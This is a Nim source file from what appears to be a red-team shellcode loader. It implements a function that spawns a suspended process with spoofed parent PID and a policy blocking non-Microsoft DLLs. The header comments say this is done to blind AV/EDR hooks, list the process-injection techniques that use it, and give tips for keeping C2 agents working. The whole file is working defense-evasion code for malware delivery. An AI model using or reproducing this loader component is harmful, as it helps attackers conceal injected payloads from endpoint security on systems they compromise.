##[
  Process Spawn with Extended Attributes

  Helper for spawning processes with STARTUPINFOEXA attributes:
  - PPID Spoofing (PROC_THREAD_ATTRIBUTE_PARENT_PROCESS)
  - Block Non-Microsoft DLLs (PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY)

  Used by: WTH, Process Hollowing, Worker Factory, Caro-Kann remote

  IMPORTANT - Block Non-Microsoft DLLs Limitation:
  ===============================================
  BNDM blocks ALL non-Microsoft signed DLLs, including:
  - EDR hook DLLs (intended - blocks AV/EDR visibility)
  - OpenSSL / crypto libraries (side effect - breaks HTTPS C2 agents)
  - Any third-party DLLs your shellcode depends on

  If your payload requires non-MS DLLs (e.g., C2 agents with OpenSSL):
  - Use PPID spoofing WITHOUT --block-non-ms-dlls
  - OR modify payload to use Windows native APIs (WinHTTP, Schannel)
  - OR statically link dependencies into shellcode

  BNDM is best for:
  - Pure in-memory payloads with no external dependencies
  - Testing EDR hook prevention
  - Demonstrating mitigation policy effectiveness
]##

when defined(LOADER):
  import winim/lean
  import std/strformat
  # Define flags for PPID spoofing and Block Non-MS DLLs
  const
    USE_PPID_SPOOF = PPID_PARENT_NAME != ""         # Enabled when --ppid-spoof is used
    USE_BLOCK_NON_MS = defined(blockNonMs)          # Block non-Microsoft DLLs in spawned process

  when USE_PPID_SPOOF or USE_BLOCK_NON_MS:
    # Windows API constants not in winim/lean
    const
      PROC_THREAD_ATTRIBUTE_PARENT_PROCESS = 0x00020000'u
      PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY = 0x00020007'u
      PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON = 1'u64 shl 44

    # Toolhelp32 constants/types/procs may already be declared by
    # syscalls/definitions.nim when --inject-process or --rwx-hunt is used.
    # Guard with `when not declared()` so both paths can coexist.
    when not declared(TH32CS_SNAPPROCESS):
      const TH32CS_SNAPPROCESS = 0x00000002'u32
    when not declared(MAX_PATH):
      const MAX_PATH = 260

    when not declared(PROCESSENTRY32):
      type
        PROCESSENTRY32* {.pure.} = object
          dwSize*: DWORD
          cntUsage*: DWORD
          th32ProcessID*: DWORD
          th32DefaultHeapID*: ULONG_PTR
          th32ModuleID*: DWORD
          cntThreads*: DWORD
          th32ParentProcessID*: DWORD
          pcPriClassBase*: LONG
          dwFlags*: DWORD
          szExeFile*: array[MAX_PATH, char]

    when not declared(CreateToolhelp32Snapshot):
      proc CreateToolhelp32Snapshot*(dwFlags: DWORD, th32ProcessID: DWORD): HANDLE {.stdcall, dynlib: "kernel32", importc: "CreateToolhelp32Snapshot".}
    when not declared(Process32First):
      proc Process32First*(hSnapshot: HANDLE, lppe: ptr PROCESSENTRY32): BOOL {.stdcall, dynlib: "kernel32", importc: "Process32First".}
    when not declared(Process32Next):
      proc Process32Next*(hSnapshot: HANDLE, lppe: ptr PROCESSENTRY32): BOOL {.stdcall, dynlib: "kernel32", importc: "Process32Next".}

    proc spawnSuspended(cmdLinePath: string, extraFlags: DWORD = 0): PROCESS_INFORMATION =
      ## Spawn process with PPID spoofing and/or BNDM
      ## Returns PROCESS_INFORMATION with hProcess = 0 on failure

      # Count how many attributes we need
      let attrCount = (if USE_PPID_SPOOF: 1 else: 0) + (if USE_BLOCK_NON_MS: 1 else: 0)

      # Get required size for attribute list
      var size: SIZE_T = 0
      discard InitializeProcThreadAttributeList(nil, cast[DWORD](attrCount), 0, addr size)

      # Allocate buffer for attribute list
      let attrListBuf = alloc(size)
      let attrList = cast[LPPROC_THREAD_ATTRIBUTE_LIST](attrListBuf)

      # Initialize attribute list
      if InitializeProcThreadAttributeList(attrList, cast[DWORD](attrCount), 0, addr size) == 0:
        when defined(VERBOSE): echo "[!] InitializeProcThreadAttributeList failed"
        dealloc(attrListBuf)
        result.hProcess = 0
        return

      var hParent: HANDLE = 0

      # Add PPID spoofing attribute
      when USE_PPID_SPOOF:
        # Find parent process by name
        let hSnapshot = CreateToolhelp32Snapshot(cast[DWORD](TH32CS_SNAPPROCESS), cast[DWORD](0))
        if hSnapshot != INVALID_HANDLE_VALUE:
          var pe32: PROCESSENTRY32
          pe32.dwSize = cast[DWORD](sizeof(PROCESSENTRY32))

          if Process32First(hSnapshot, addr pe32) != 0:
            while true:
              let exeName = cast[cstring](addr pe32.szExeFile[0])
              if $exeName == PPID_PARENT_NAME:
                hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pe32.th32ProcessID)
                if hParent != 0:
                  discard UpdateProcThreadAttribute(
                    attrList, cast[DWORD](0),
                    cast[DWORD_PTR](PROC_THREAD_ATTRIBUTE_PARENT_PROCESS),
                    addr hParent, sizeof(HANDLE).SIZE_T,
                    nil, nil
                  )
                  when defined(VERBOSE): echo &"[+] PPID spoofing: parent = {PPID_PARENT_NAME} (PID {pe32.th32ProcessID})"
                break

              if Process32Next(hSnapshot, addr pe32) == 0:
                break

          CloseHandle(hSnapshot)

      # Add Block Non-Microsoft DLLs attribute
      when USE_BLOCK_NON_MS:
        var mitigationPolicy: uint64 = PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON
        discard UpdateProcThreadAttribute(
          attrList, cast[DWORD](0),
          cast[DWORD_PTR](PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY),
          addr mitigationPolicy, sizeof(uint64).SIZE_T,
          nil, nil
        )
        when defined(VERBOSE): echo "[+] Block non-MS DLLs: enabled"

      # Setup STARTUPINFOEXA
      var si: STARTUPINFOEXA
      si.StartupInfo.cb = cast[DWORD](sizeof(STARTUPINFOEXA))
      si.lpAttributeList = attrList

      # Prepare command line (mutable)
      var cmdLine = newString(cmdLinePath.len + 1)
      cmdLine[0 ..< cmdLinePath.len] = cmdLinePath
      cmdLine[cmdLinePath.len] = '\0'

      # Create process with extended attributes
      var pi: PROCESS_INFORMATION
      let success = CreateProcessA(
        nil, cast[LPSTR](addr cmdLine[0]),
        nil, nil, FALSE,
        CREATE_SUSPENDED or EXTENDED_STARTUPINFO_PRESENT or extraFlags,
        nil, nil,
        cast[LPSTARTUPINFOA](addr si.StartupInfo), addr pi
      )

      # Cleanup
      DeleteProcThreadAttributeList(attrList)
      dealloc(attrListBuf)
      if hParent != 0:
        CloseHandle(hParent)

      if success == 0:
        when defined(VERBOSE): echo &"[!] CreateProcess failed: {GetLastError()}"
        result.hProcess = 0
      else:
        result = pi
